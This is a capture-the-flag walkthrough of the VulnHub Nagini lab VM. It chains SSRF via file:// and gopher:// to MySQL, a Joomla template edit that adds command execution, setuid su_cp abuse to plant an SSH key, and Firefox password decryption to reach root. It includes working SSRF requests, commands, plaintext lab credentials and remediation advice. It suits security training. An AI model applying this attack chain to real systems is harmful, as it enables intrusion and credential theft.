# Harry Potter: Nagini — Security Walkthrough

| | |
|---|---|
| **Lab** | VulnHub — HarryPotter: Nagini (Part 2 of 3 in the HarryPotter VM series) |
| **Author** | Mansoor R (@time4ster) |
| **Difficulty** | Medium |
| **Target hostname** | `Nagini` |
| **Guest IP** | `10.0.2.15` (VirtualBox NAT) |
| **Assessment date** | 31 December 2026 |
| **Result** | Full compromise — `www-data` → `hermoine` → `root`; **3 of 3 horcruxes recovered** |

> **Scope note:** This is an isolated, intentionally vulnerable training VM. All testing described here was performed against the local Nagini lab machine only.
>
> **Report hygiene:** Literal exploit payloads (the one-line PHP command handler and the raw Gopher/MySQL packet bytes) are deliberately described rather than reproduced, to avoid antivirus false positives. Every step, parameter, query and output is still documented so the chain can be reproduced.

---

## 1. Executive Summary

Nagini hides three horcruxes. The machine was compromised through a chain of weaknesses:

1. A world-readable `note.txt` pointed to an internal resource fetcher and an HTTP/3 service.
2. The fetcher, `/internalResourceFeTcher.php`, had **no scheme restrictions** and allowed `file://` and `gopher://` — a full SSRF.
3. A web-accessible Joomla backup file, `configuration.php.bak`, leaked the local MySQL account `goblin` with an **empty password**.
4. Gopher SSRF was used to speak the MySQL protocol to `127.0.0.1:3306`, reset the `site_admin` Joomla password, and log in to the admin panel.
5. The Joomla template editor was used to add a PHP command handler to Protostar's `error.php`, giving command execution as `www-data`.
6. A world-readable credential file in `/home/snape` (base64, not encryption) gave SSH access as `snape`.
7. A setuid-`hermoine` helper, `/home/hermoine/bin/su_cp`, was abused to install an SSH public key into hermoine's account → `hermoine` → **horcrux 2**.
8. Saved Firefox credentials for `http://nagini.hogwarts` decrypted to the **root** password → `root` → **horcrux 3**.

### Horcruxes at a glance

| # | Horcrux | Path on target | Read as | Flag |
|---|---|---|---|---|
| 1 | 3 | `/var/www/html/horcrux1.txt` | `www-data` (world-readable, owned by `ron`) | `horcrux_{MzogU2x5dGhFcmlOJ3MgTG9jS0VldCBkRXN0cm9ZZUQgYlkgUm9O}` |
| 2 | 4 | `/home/hermoine/horcrux2.txt` | `hermoine` (mode `440`) | `horcrux_{NDogSGVsZ2EgSHVmZmxlcHVmZidzIEN1cCBkZXN0cm95ZWQgYnkgSGVybWlvbmU=}` |
| 3 | 5 | `/root/horcrux3.txt` | `root` (mode `644` inside `700` `/root`) | `horcrux_{NTogRGlhZGVtIG9mIFJhdmVuY2xhdyBkZXN0cm95ZWQgYnkgSGFycnk=}` |

Decoded inner strings:

- Horcrux 3: `3: SlythEriN's LocKEet dEstroYeD bY RoN`
- Horcrux 4: `4: Helga Hufflepuff's Cup destroyed by Hermione`
- Horcrux 5: `5: Diadem of Ravenclaw destroyed by Harry`

`/root/horcrux3.txt` confirms the count for this VM: **"Horcruxes Hidden in this VM: 3 horcruxes"**.

---

## 2. Lab Environment and Access Setup

### 2.1 Why 10.0.2.15 is not directly reachable

VirtualBox's default NAT gives the guest `10.0.2.15` inside its own private virtual network. That address is **not routable from the Windows host or from WSL**, so a direct `ping 10.0.2.15` fails.

The VM's IP was confirmed two ways:

- The VirtualBox console banner: `Machine IP: 10.0.2.15`
- `hostname -I` via an SSH session: `10.0.2.15 fd17:...` (plus IPv6 link-local)

To reach the lab from the host, temporary **VirtualBox NAT port-forward rules** were added at runtime:

| Host bind | Guest target | Purpose |
|---|---|---|
| `127.0.0.1:20080` | `10.0.2.15:80` | Web access from Windows / Burp |
| `127.0.0.1:20022` | `10.0.2.15:22` | SSH access from Windows |
| `172.23.224.1:20080` | `10.0.2.15:80` | Web access from Kali WSL |
| `172.23.224.1:20022` | `10.0.2.15:22` | SSH access from Kali WSL |

A wider set of candidate ports was forwarded during discovery (`fwd21`, `fwd22`, … `fwd27017`), but only **22/tcp** and **80/tcp** turned out to be real external services. (VirtualBox NAT accepts the host-side TCP connection even when the guest port is closed, so a plain "port open" check is misleading; service banners and protocol responses were used instead.)

Example of the VirtualBox commands used:

```powershell
VBoxManage controlvm "Nagini" natpf1 "fwd80,tcp,127.0.0.1,20080,,80"
VBoxManage controlvm "Nagini" natpf1 "fwd22,tcp,127.0.0.1,20022,,22"
```

### 2.2 Tools used

- **Nmap 7.99** — port state, service/version detection and NSE scripts (`ssh-auth-methods`, `http-enum`, etc.) — see §3.1 and §10.7.
- **Burp Suite Community Edition 2026.12.4** with the MCP server extension — HTTP proxy capture, HTTP history evidence, Repeater tabs and screenshots (see §6).
- **VirtualBox `VBoxManage`** — NAT port forwarding.
- **Kali Linux WSL** — `nmap`, `gobuster`, `ffuf`, `searchsploit`, `ssh`, `ssh-keygen`, `sshpass`, Python 3.
- **Python** — `requests`, `paramiko`, custom Gopher/MySQL payload builder.
- **Gopherus** MySQL payload technique (Python 2 tool; logic ported to Python 3 because the installed Python 2 lacked `argparse`).
- **firepwd-ng** — Firefox `key4.db` / `logins.json` credential decryption.

---

## 3. Reconnaissance

### 3.1 Nmap scanning

Because the VM sits behind VirtualBox NAT, Nmap 7.99 (from Kali WSL) was run against the **host-forwarded ports** `172.23.224.1:20022` (→ guest `10.0.2.15:22`) and `172.23.224.1:20080` (→ guest `10.0.2.15:80`).

**1. Port-state check with reasons**

```bash
nmap -Pn -p 20022,20080 --reason 172.23.224.1
```

```text
PORT      STATE SERVICE REASON
20022/tcp open  unknown syn-ack ttl 128
20080/tcp open  unknown syn-ack ttl 128
```

**2. Service/version detection + default NSE scripts**

```bash
nmap -Pn -sC -sV -T4 -p 20022,20080 172.23.224.1 -oN 01_default_scripts_versions.txt
```

```text
PORT      STATE SERVICE VERSION
20022/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 48:df:48:37:25:94:c4:74:6b:2c:62:73:bf:b4:9f:a9 (RSA)
|   256 1e:34:18:17:5e:17:95:8f:70:2f:80:a6:d5:b4:17:3e (ECDSA)
|_  256 3e:79:5f:55:55:3b:12:75:96:b4:3e:e3:83:7a:54:94 (ED25519)
20080/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Site doesn't have a title (text/html).
MAC Address: 00:15:5D:AF:2C:5A (Microsoft)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**3. Targeted HTTP + SSH NSE scripts**

```bash
nmap -Pn -sV --version-light -T4 -p 20022,20080 \
  --script "banner,ssh-hostkey,ssh-auth-methods,http-title,http-headers,http-methods,http-server-header,http-enum" \
  172.23.224.1 -oN 02_targeted_scripts.txt
```

```text
20022/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-auth-methods: 
|   Supported authentication methods: 
|     publickey
|_    password
|_banner: SSH-2.0-OpenSSH_7.9p1 Debian-10+deb10u2
| ssh-hostkey: 
|   2048 48:df:48:37:25:94:c4:74:6b:2c:62:73:bf:b4:9f:a9 (RSA)
|   256 1e:34:18:17:5e:17:95:8f:70:2f:80:a6:d5:b4:17:3e (ECDSA)
|_  256 3e:79:5f:55:55:3b:12:75:96:b4:3e:e3:83:7a:54:94 (ED25519)
20080/tcp open  http    Apache httpd 2.4.38 ((Debian))
| http-methods: 
|_  Supported Methods: HEAD GET POST OPTIONS
| http-headers: 
|   Date: Thu, 31 Dec 2026 03:55:06 GMT
|   Server: Apache/2.4.38 (Debian)
|   Last-Modified: Fri, 02 Apr 2021 15:26:26 GMT
|   ETag: "61-5befef8ab2764"
|   Accept-Ranges: bytes
|   Content-Length: 97
|   Vary: Accept-Encoding
|   Connection: close
|   Content-Type: text/html
|   
|_  (Request type: HEAD)
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.38 (Debian)
MAC Address: 00:15:5D:AF:2C:5A (Microsoft)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**4. NSE directory enumeration (`http-enum`)**

```bash
nmap -Pn -sV -p 20080 --script http-enum \
  --script-args http-enum.displayall=true 172.23.224.1 -oN 05_http_enum_displayall.txt
```

```text
PORT      STATE SERVICE VERSION
20080/tcp open  http    Apache httpd 2.4.38 ((Debian))
| http-enum: 
|   /joomla/administrator: Possible admin folder (301 Moved Permanently)
|   /sdk/../../../../../../../etc/vmware/hostd/vmInventory.xml: Possible path traversal in VMWare (CVE-2009-3733) (400 Bad Request)
|   /sdk/%2E%2E/%2E%2E/%2E%2E/%2E%2E/%2E%2E/%2E%2E/%2E%2E/etc/vmware/hostd/vmInventory.xml: Possible path traversal in VMWare (CVE-2009-3733) (400 Bad Request)
|   /../../../../../../../../../../etc/passwd: Possible path traversal in URI (400 Bad Request)
|   /../../../../../../../../../../boot.ini: Possible path traversal in URI (400 Bad Request)
|   /icons/: Potentially interesting folder (403 Forbidden)
|_  /server-status/: Potentially interesting folder (403 Forbidden)
|_http-server-header: Apache/2.4.38 (Debian)
MAC Address: 00:15:5D:AF:2C:5A (Microsoft)
```

The `http-enum` probe produced a small number of 400 responses for generic path-traversal payloads (VMware `vmInventory.xml`, `/etc/passwd`, `boot.ini`); these are false positives caused by the NSE probe list, not real vulnerabilities. Its useful finding was `/joomla/administrator/` (301 redirect to the Joomla administrator login), along with the 403-protected `/icons/` and `/server-status/` folders.

| Nmap command / technique | Purpose | Nagini result |
|---|---|---|
| `-Pn -p 20022,20080 --reason` | Port state + reason without host discovery | `20022/tcp open syn-ack`, `20080/tcp open syn-ack` |
| `-sC -sV -T4` | Version detection + default scripts | OpenSSH 7.9p1 Debian 10+deb10u2; Apache httpd 2.4.38 (Debian); OS Linux |
| `--script ssh-auth-methods` | Enumerate SSH authentication | `publickey`, **`password`** enabled |
| `--script ssh-hostkey,banner` | Host key fingerprints / banner | RSA, ECDSA, ED25519 keys; SSH-2.0 banner |
| `--script http-methods` | Allowed HTTP verbs | `HEAD GET POST OPTIONS` |
| `--script http-headers,http-title` | Server headers and page title | `Server: Apache/2.4.38 (Debian)`; no title |
| `--script http-enum --script-args http-enum.displayall=true` | NSE web path discovery | `/joomla/administrator` (301), `/icons/` (403), `/server-status/` (403) |
| `-sV --version-all` on forwarded `23306` | Verify whether MySQL is externally reachable | `open tcpwrapped` (not MySQL; see caveat) |

**VirtualBox NAT caveat and the "open" MySQL port:** To verify the SSRF finding, a temporary forward was added for guest port 3306 (`172.23.224.1:23306 → 10.0.2.15:3306`). A TCP connect scan reported `23306/tcp open` even though no MySQL service was actually reachable, because VirtualBox NAT completes the host-side TCP handshake itself. Re-scanning with `-sV --version-all` returned `open tcpwrapped` (no banner), while `/proc/net/tcp` read through the SSRF showed MySQL listening only on `127.0.0.1:3306`. The temporary rule was deleted after the test. **Technique:** on VirtualBox NAT offloads, confirm "open" ports with `-sV` or an application-level probe, and do not trust bare TCP connect results.

The `ssh-auth-methods` result (**password login enabled**) is relevant to the later credential step: snape's Base64-encoded password could be used directly over SSH on forwarded port 20022.

### 3.2 External services

| Port | Protocol | Service / Banner |
|---|---|---|
| 22/tcp | SSH | `SSH-2.0-OpenSSH_7.9p1 Debian-10+deb10u2` |
| 80/tcp | HTTP | `Apache/2.4.38 (Debian)` — PHP 7.3.27 |
| 3306/tcp | MySQL | **Loopback only** (`127.0.0.1:3306`), observed via `/proc/net/tcp` |
| 443/udp | QUIC / HTTP3 | UDP listener `0.0.0.0:443`, observed via `/proc/net/udp` |

The loopback MySQL listener was confirmed through the SSRF file read (`file:///proc/net/tcp`):

```
sl  local_address rem_address   st ...
0: 0100007F:0CEA 00000000:0000 0A ... uid 107 ...   # 127.0.0.1:3306
1: 00000000:0016 00000000:0000 0A ... uid 0   ...   # 0.0.0.0:22
```

`/proc/net/udp` showed `00000000:01BB` → `0.0.0.0:443`, matching the HTTP/3 note.

### 3.3 Web root and directory enumeration

- `GET /` returned a simple landing page containing only `harry_potter_2.jpg`.
- Directory brute force (`gobuster` with `dirb/common.txt`):

```
.htaccess            (403)
.htpasswd            (403)
.hta                 (403)
index.html           (200)
joomla               (301) -> /joomla/
server-status        (403)
```

Additional found paths:

| Path | Status | Notes |
|---|---|---|
| `/note.txt` | 200 | Hint file — 234 bytes |
| `/internalResourceFeTcher.php` | 200 | Internal URL fetcher (SSRF) |
| `/joomla/` | 200 | Joomla CMS |
| `/joomla/configuration.php.bak` | 200 | Exposed backup config (1978 bytes, `application/x-trash`) |
| `/joomla/administrator/` | 200 | Joomla admin login |

**`/note.txt` contents:**

```
Hello developers!!


I will be using our new HTTP3 Server at https://quic.nagini.hogwarts for further communications.
All developers are requested to visit the server regularly for checking latest announcements.


Regards,
site_amdin
```

The note hints at the HTTP/3 vhost `quic.nagini.hogwarts`. UDP/443 was indeed listening. The same fetcher page (`/internalResourceFeTcher.php`) was already exposed on TCP/80, so exploitation was performed directly over HTTP/1.1.

### 3.4 Joomla version

From `/joomla/administrator/manifests/files/joomla.xml` and `/joomla/language/en-GB/en-GB.xml`:

```xml
<version>3.9.25</version>
<creationDate>February 2021</creationDate>
```

This is an outdated Joomla 3.9 release running on PHP 7.3.27.

### 3.5 Exposed configuration backup

`GET /joomla/configuration.php.bak` returned the Joomla configuration class. Key values:

| Setting | Value |
|---|---|
| `$dbtype` | `mysqli` |
| `$host` | `localhost` |
| `$user` | `goblin` |
| `$password` | *(empty)* |
| `$db` | `joomla` |
| `$dbprefix` | `joomla_` |
| `$secret` | `ILhwP6HTYKcN7qMh` |
| `$mailfrom` | `site_admin@nagini.hogwarts` |
| `$log_path` | `/var/www/html/joomla/administrator/logs` |
| `$tmp_path` | `/var/www/html/joomla/tmp` |

The SMTP domain and Joomla user strongly suggested a Joomla administrator named `site_admin` — confirmed later in the admin panel.

**Burp evidence:** this request was captured in Burp Proxy history (see §6, Figure 2).

---

## 4. Exploitation

### 4.1 SSRF in `internalResourceFeTcher.php`

The endpoint accepts `url` as a GET parameter and fetches it server-side. Reading its source through the SSRF itself (`file:///var/www/html/internalResourceFeTcher.php`) showed that the scheme restriction was commented out and the code simply passed user input to a server-side HTTP transfer with response return enabled.

Key behavioural findings:

- The scheme allowlist check (a commented-out check for `http`/`https`) was disabled.
- libcurl was used with default protocol support, which includes `file://` and `gopher://`.
- The response body was echoed back to the caller.

Because of this, the endpoint can both read local files and send arbitrary bytes to any TCP service reachable from the web server.

**Proof — local file read:**

```http
GET /internalResourceFeTcher.php?url=file%3A%2F%2F%2Fetc%2Fpasswd HTTP/1.1
Host: 127.0.0.1:20080
```

The response body appended `/etc/passwd` after the page HTML. Relevant accounts:

```
root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
mysql:x:107:115:MySQL Server,,,:/nonexistent:/bin/false
snape:x:1000:1000:Snape,,,:/home/snape:/bin/bash
ron:x:1001:1001::/home/ron:/bin/sh
hermoine:x:1002:1002::/home/hermoine:/bin/bash
```

This identified the three real users: **snape**, **ron**, and **hermoine**. The same SSRF response is captured in Burp Repeater in Figure 3 (§6).

### 4.2 SSRF → local MySQL through `gopher://`

MySQL was bound to `127.0.0.1:3306` only, so it was unreachable externally. However, the SSRF runs on the same host and can connect to loopback. The leaked credentials — `goblin` with an empty password — can authenticate over the MySQL protocol.

**Payload concept (bytes not reproduced):**

- MySQL expects a server greeting first, but a Gopher request sends client data immediately. With an empty password the handshake response does not depend on the server's scramble, so a one-shot pipelined payload works.
- The payload is a MySQL client handshake response for user `goblin` with an empty authentication response, followed by a `COM_QUERY` packet and a `COM_QUIT`.
- The raw packet bytes are percent-encoded and placed after the `gopher://127.0.0.1:3306/_` prefix in the `url` parameter.

> **Implementation notes**
> - Gopherus (Python 2) failed to run due to a missing `argparse` module, so the small MySQL payload generator was ported to Python 3.
> - The first byte of the payload must be percent-encoded with a leading `%` (the encoded payload starts with `%a5%00%00%01%85…`). Without it the literal characters `a5` were sent and the server closed the connection.
> - `curl_exec()` returned an empty body even when the update executed; success was confirmed by logging in with the new password. This matches the known quirk that the Gopher one-shot response is not reliably returned by PHP's curl.

**Database change made as `goblin` (via Joomla's `joomla_users` table):**

- Target user: `site_admin`
- New password value stored: MD5 hash `47ec2dd791e31e2ef2076caf64ed9b3d`
- Plaintext corresponding to that hash: `test123456`
- Joomla 3 still accepts legacy MD5 password hashes.

**Result:** login succeeded at `http://127.0.0.1:20080/joomla/administrator/` with:

```
site_admin : test123456
```

The admin dashboard loaded with a valid session cookie.

### 4.3 Joomla admin → command execution via Protostar `error.php`

Template enumeration from `com_templates`:

| Template ID | Template |
|---|---|
| 503 | Beez3 |
| 506 | **Protostar** |

Protostar's `error.php` editor is reachable at:

```
/joomla/administrator/index.php?option=com_templates&view=template&id=506&file=ZXJyb3IucGhw
```

(`ZXJyb3IucGhw` is base64 for `error.php`.)

The template manager POSTs the file to the same URL with `task=template.apply`, `jform[source]`, `jform[extension_id]=506`, `jform[filename]=error.php`, and the per-session CSRF token.

**Injection method (payload not reproduced here):**

A short PHP handler was prepended to Protostar's `error.php` that:

1. checks for the request parameter `cmd`;
2. executes its value through PHP's process-execution function;
3. prints the command output inside `<pre>` tags.

The first attempt tried to drop a standalone PHP shell at `/var/www/html/shell.php`; this failed with `Permission denied` because `/var/www/html` is owned by `root` while the web process runs as `www-data`. Switching to direct command execution inside `error.php` avoided the write-permission problem.

**Trigger:** Joomla renders Protostar's `error.php` on a 404:

```http
GET /joomla/index.php/nonexistent-trigger-xyz?cmd=id HTTP/1.1
Host: 127.0.0.1:20080
```

The 404 response contained:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
Nagini
```

Burp Repeater capture of this request/response is shown in Figure 5 (§6).

### 4.4 `www-data` → `snape` → `hermoine`

With command execution as `www-data`, the web root was listed:

```
-r--r--r-- 1 ron  ron   63 Apr  4  2021 horcrux1.txt
```

**Horcrux 1 recovered:**

```bash
cat /var/www/html/horcrux1.txt
# horcrux_{MzogU2x5dGhFcmlOJ3MgTG9jS0VldCBkRXN0cm9ZZUQgYlkgUm9O}
```

Burp Repeater capture of the same SSRF file read is shown in Figure 4 (§6).

A filesystem search from `www-data` surfaced two horcrux files:

```
/var/www/html/horcrux1.txt
/home/hermoine/horcrux2.txt   (mode -r--r----- hermoine hermoine)
```

`horcrux2.txt` could not be read as `www-data`.

**snape's credentials:**

```bash
cat /home/snape/.creds.txt
# TG92ZUBsaWxseQ==
base64 -d /home/snape/.creds.txt
# Love@lilly
```

The file is world-readable and the value is merely Base64-encoded, not encrypted. SSH was available on the forwarded port `20022`.

SSH as `snape` with password `Love@lilly`:

```
uid=1000(snape) gid=1000(snape) groups=1000(snape)
Nagini
```

As `snape`, listing `/home/hermoine` revealed:

- `horcrux2.txt` — not readable by snape
- `.gnupg/`, `.mozilla/` — private to hermoine (`700`)
- `.ssh/` — writable by hermoine
- `bin/su_cp` — `-rwsr-xr-x 1 hermoine hermoine`, a **setuid-hermoine copy utility**

`su_cp` is effectively `cp` running with hermoine's privileges. It was abused to install an attacker SSH key for hermoine:

1. Generated an Ed25519 key pair on the attacking machine.
2. Wrote the public key to `/tmp/authorized_keys` (mode `644`).  
   *A first attempt placing the key in `/home/snape` failed: `su_cp` runs as hermoine and could not read snape's `600` file.*
3. Executed:

```bash
/home/hermoine/bin/su_cp /tmp/authorized_keys /home/hermoine/.ssh/
```

Result:

```
-rw-r--r-- 1 hermoine snape 93 ... /home/hermoine/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPcmIRax3WCZskvCOPanaOLH+7j/DlK/RAgDlLHK5y1i lab-pentest
```

SSH login as `hermoine` using the matching private key succeeded:

```
uid=1002(hermoine) gid=1002(hermoine) groups=1002(hermoine)
Nagini
```

**Horcrux 2 recovered:**

```bash
cat /home/hermoine/horcrux2.txt
# horcrux_{NDogSGVsZ2EgSHVmZmxlcHVmZidzIEN1cCBkZXN0cm95ZWQgYnkgSGVybWlvbmU=}
```

### 4.5 `hermoine` → `root` via saved Firefox credentials

hermoine's Firefox profile:

```
/home/hermoine/.mozilla/firefox/g2mhbq0o.default/
```

Interesting files:

- `key4.db` — Firefox key database
- `logins.json` — saved login entries

`logins.json` contained one entry for `http://nagini.hogwarts`, encrypted with the Firefox NSS master key stored in `key4.db`.

Both files were copied from the target (base64 over SSH) into a local analysis directory containing `key4.db` and `logins.json`.

The original `firepwd.py` failed with:

```
Error: Unexpected key length 24. Not 32 or 48.
```

The `firepwd-ng.py` variant handled this profile correctly:

```bash
python3 firepwd-ng.py -d /tmp/hermoine_profile
```

Output:

```
[INFO] - Reading key4-db: verifying master_password
	[!] Master password is correct.
[INFO] - Reading key4-db: obtaining master_key
	[!] Decrypted master_key : 233bb64646075d9dfe8c464f94f4df235234d94f4c2334940808080808080808

[INFO] - Decrypted 1 logins

  URL: http://nagini.hogwarts
  User: root
  Pass: @Alohomora#123
```

**Root credentials:** `root : @Alohomora#123`

SSH as `root` succeeded:

```
uid=0(root) gid=0(root) groups=0(root)
Nagini
```

**Horcrux 3 recovered:**

```bash
cat /root/horcrux3.txt
```

The file contains the author banner, a confirmation, and the flag:

```
Horcruxes Hidden in this VM: 3 horcruxes

You have successfully pwned Nagini machine.
Here is your third hocrux: horcrux_{NTogRGlhZGVtIG9mIFJhdmVuY2xhdyBkZXN0cm95ZWQgYnkgSGFycnk=}
```

---

## 5. All Flags

| Seq. | Horcrux index | Path | Access level | Flag |
|---|---|---|---|---|
| 1 | 3 | `/var/www/html/horcrux1.txt` | `www-data` (world-readable) | `horcrux_{MzogU2x5dGhFcmlOJ3MgTG9jS0VldCBkRXN0cm9ZZUQgYlkgUm9O}` |
| 2 | 4 | `/home/hermoine/horcrux2.txt` | `hermoine` | `horcrux_{NDogSGVsZ2EgSHVmZmxlcHVmZidzIEN1cCBkZXN0cm95ZWQgYnkgSGVybWlvbmU=}` |
| 3 | 5 | `/root/horcrux3.txt` | `root` | `horcrux_{NTogRGlhZGVtIG9mIFJhdmVuY2xhdyBkZXN0cm95ZWQgYnkgSGFycnk=}` |

Decoded inner values:

| Flag | Base64 inner text decoded |
|---|---|
| 1 | `3: SlythEriN's LocKEet dEstroYeD bY RoN` |
| 2 | `4: Helga Hufflepuff's Cup destroyed by Hermione` |
| 3 | `5: Diadem of Ravenclaw destroyed by Harry` |

---

## 6. Burp Suite Usage, Results and Screenshots

Burp Suite Community Edition 2026.12.4 (with the Burp MCP extension) was used as the HTTP workbench for the assessment. Requests were observed in **Proxy → HTTP history** (nine requests to the Nagini target `127.0.0.1:20080` are visible), saved as **Repeater** tabs, and re-sent from the Repeater UI to verify responses. All screenshots below were captured from the live Burp window during the assessment.

### 6.1 Burp Proxy — HTTP history

HTTP history recorded the full target interaction: the landing page, `note.txt`, the leaked `configuration.php.bak`, the SSRF probes (`/etc/passwd`, `/proc/net/tcp`, `horcrux1.txt`), the Joomla administrator page, the Joomla version manifest, and the `cmd=id` 404 trigger.

![Figure 1 — Burp Proxy → HTTP history: GET /note.txt selected. The response reveals the HTTP/3 hint at https://quic.nagini.hogwarts.](screenshots/burp_http_history_note.png)

![Figure 2 — Burp Proxy → HTTP history: GET /joomla/configuration.php.bak. The response leaks DB user goblin with an empty password, plus database joomla, prefix joomla_ and secret ILhwP6HTYKcN7qMh.](screenshots/burp_http_history_config_backup.png)

### 6.2 Burp Repeater — SSRF, horcrux 1 and RCE proof

Repeater tabs were created for the key proof-of-concepts and re-sent from the Burp UI:

| Repeater tab | Request | Result captured |
|---|---|---|
| `Nagini - Joomla config backup leak` | `GET /joomla/configuration.php.bak` | 200 OK; leaked DB configuration |
| `Nagini - SSRF file read /etc/passwd` | `GET /internalResourceFeTcher.php?url=file%3A%2F%2F%2Fetc%2Fpasswd` | 200 OK; local users incl. `snape`, `ron`, `hermoine` |
| `Nagini - SSRF read horcrux1` | `GET /internalResourceFeTcher.php?url=file%3A%2F%2F%2Fvar%2Fwww%2Fhtml%2Fhorcrux1.txt` | 200 OK; horcrux 1 flag |
| `Nagini - RCE proof (cmd=id)` | `GET /joomla/index.php/nonexistent-trigger-xyz?cmd=id` | 404 page containing `uid=33(www-data)` |

![Figure 3 — Burp Repeater: SSRF file read of /etc/passwd. The response body lists www-data (33), mysql (107), snape (1000), ron (1001) and hermoine (1002).](screenshots/burp_repeater_ssrf_passwd.png)

![Figure 4 — Burp Repeater: SSRF file read of /var/www/html/horcrux1.txt returns the first flag.](screenshots/burp_repeater_ssrf_horcrux1.png)

![Figure 5 — Burp Repeater: Protostar error.php cmd=id trigger returns HTTP 404 with uid=33(www-data) gid=33(www-data) groups=33(www-data). The preceding warning shows the failed attempt to write /var/www/html/shell.php (Permission denied).](screenshots/burp_repeater_rce_id.png)

### 6.3 Captured request/response pairs (raw text)

Key captured request/response pair (from Proxy history):

```http
GET /joomla/configuration.php.bak HTTP/1.1
Host: 127.0.0.1:20080
Accept: */*
Connection: close
```

```http
HTTP/1.1 200 OK
Server: Apache/2.4.38 (Debian)
Content-Type: application/x-trash
Content-Length: 1978

<?php
class JConfig {
    ...
    public $host = 'localhost';
    public $user = 'goblin';
    public $password = '';
    public $db = 'joomla';
    public $dbprefix = 'joomla_';
    public $secret = 'ILhwP6HTYKcN7qMh';
    ...
}
```

SSRF proof captured in Burp history:

```http
GET /internalResourceFeTcher.php?url=file%3A%2F%2F%2Fetc%2Fpasswd HTTP/1.1
Host: 127.0.0.1:20080
```

The response contained the appended `/etc/passwd` contents (shown in §4.1).

> The post-authentication exploitation steps (MySQL Gopher payload, Joomla template edit, SSH pivot, credential decryption) were scripted with Python/SSH from Kali WSL for reliability and repeatability. Burp was used for the web discovery, evidence capture, and Repeater hand-off.

---

## 7. Attack Chain Diagram

```
VirtualBox NAT (guest 10.0.2.15)
        │  host port-forward 127.0.0.1:20080 / :20022
        ▼
Apache 2.4.38 (Debian)
  ├─ /                      → static Harry Potter image only
  ├─ /note.txt              → hint: HTTP/3 quic.nagini.hogwarts
  ├─ /joomla/               → Joomla 3.9.25
  │    └─ configuration.php.bak → DB goblin : (empty)
  └─ /internalResourceFeTcher.php (SSRF: file:// + gopher://)
        │
        ├─ file:///etc/passwd  → users snape, ron, hermoine
        └─ gopher://127.0.0.1:3306 (MySQL, goblin, no password)
                │
                └─ UPDATE joomla_users (site_admin password → MD5 of test123456)
                                │
                                ▼
                 Joomla admin (site_admin / test123456)
                                │
                 Template editor: Protostar error.php → PHP command handler
                                │
                                ▼
                          www-data RCE
                                │
                 ┌──────────────┴────────────────┐
                 ▼                               ▼
     horcrux1.txt (RON)              /home/snape/.creds.txt
     flag 1                          Base64 → Love@lilly
                                             │
                                             ▼
                                       SSH as snape
                                             │
                          SUID su_cp (owner hermoine) + /tmp/authorized_keys
                                             │
                                             ▼
                                       SSH as hermoine (key)
                                             │
                                ┌────────────┴──────────────┐
                                ▼                           ▼
                      horcrux2.txt (hermoine)     Firefox profile
                      flag 2                       key4.db + logins.json
                                                           │
                                               firepwd-ng → root : @Alohomora#123
                                                           │
                                                           ▼
                                                     SSH as root
                                                           │
                                                           ▼
                                                   /root/horcrux3.txt
                                                   flag 3 + "pwned Nagini"
```

---

## 8. Findings and Remediation

| # | Finding | Severity | Evidence | Remediation |
|---|---|---|---|---|
| 1 | Joomla backup config exposed (`configuration.php.bak`) | High | Leaked DB user `goblin`, empty DB password, Joomla secret, paths, mail user | Remove backup files from web root; add deny rules for `*.bak`/`*.old`/`*.save`; never store backups inside the document root. |
| 2 | Unrestricted SSRF in `internalResourceFeTcher.php` | Critical | Commented-out scheme check; `file://` read of `/etc/passwd`; `gopher://` to MySQL | Remove the endpoint or enforce an allowlist (`http`/`https` only), block loopback/private ranges, disable `gopher://`/`file://`, validate resolved IPs, require authentication. |
| 3 | Local MySQL account `goblin` with empty password | Critical | `configuration.php.bak`; SSRF Gopher handshake authenticated and updated Joomla users | Set a strong DB password; restrict `goblin` to only required DB/table privileges (no arbitrary `UPDATE` on `joomla_users`); bind MySQL to socket/localhost and limit web-process access. |
| 4 | Outdated Joomla 3.9.25 and PHP 7.3.27 | High | Version manifests; Joomla admin obsolete-PHP warning | Upgrade Joomla to a supported release and PHP to a supported branch; remove unused extensions/templates; restrict administrator access. |
| 5 | Joomla template editor allows arbitrary PHP code | High | Admin edit of Protostar `error.php` → `www-data` command execution | Restrict template editing (`com_templates`) to break-glass admins; make template files read-only; monitor file integrity; don't grant admin access without MFA/network controls. |
| 6 | Credentials stored in world-readable Base64 file | High | `/home/snape/.creds.txt` (`0644`) → `Love@lilly` | Never store credentials in home directories; if unavoidable, use a proper secret store and `0600`; rotate the password. |
| 7 | Setuid-hermoine `su_cp` allows arbitrary file copy | High | `/home/hermoine/bin/su_cp` (`-rwsr-xr-x hermoine`) copied `/tmp/authorized_keys` into hermoine's `.ssh/` | Remove setuid helpers; if absolutely needed, drop privileges and restrict source/destination paths; use `sudo` with narrow command allowlists; audit SUID files (`find / -perm -4000`). |
| 8 | Firefox saved credentials accessible to user + password-based root SSH | Critical | `key4.db` + `logins.json` decrypted to `root : @Alohomora#123`; SSH root login succeeded | Use a password manager or SSH keys; require master password/OS keyring; disable `PermitRootLogin` password auth; use unique, rotated passphrases and MFA. |
| 9 | `note.txt` exposes internal infrastructure detail | Low/Info | Revealed `quic.nagini.hogwarts` / HTTP/3 server | Remove developer notes from production web root; sanitize stack traces and internal hostnames. |

**Defence-in-depth recommendations**

- Patch and image-harden the VM before exposure: remove backup files, sample pages, and debug endpoints.
- Enforce egress controls on web servers to stop SSRF from reaching loopback/internal services (or at least detect it).
- Separate service accounts and use least privilege for DB users.
- Avoid SUID copy/backup helpers — they are equivalent to full file read/write as the file owner.
- Rotate all lab credentials if this VM is preserved; rebuild from a clean snapshot between users.

---

## 9. Lab State After Testing / Cleanup

### Changes left on the target

| Item | Detail |
|---|---|
| Joomla admin password | `site_admin` password changed to `test123456` (MD5 hash) via MySQL Gopher injection |
| Protostar `error.php` | Prepended PHP command handler; executed when Joomla renders its 404 error page |
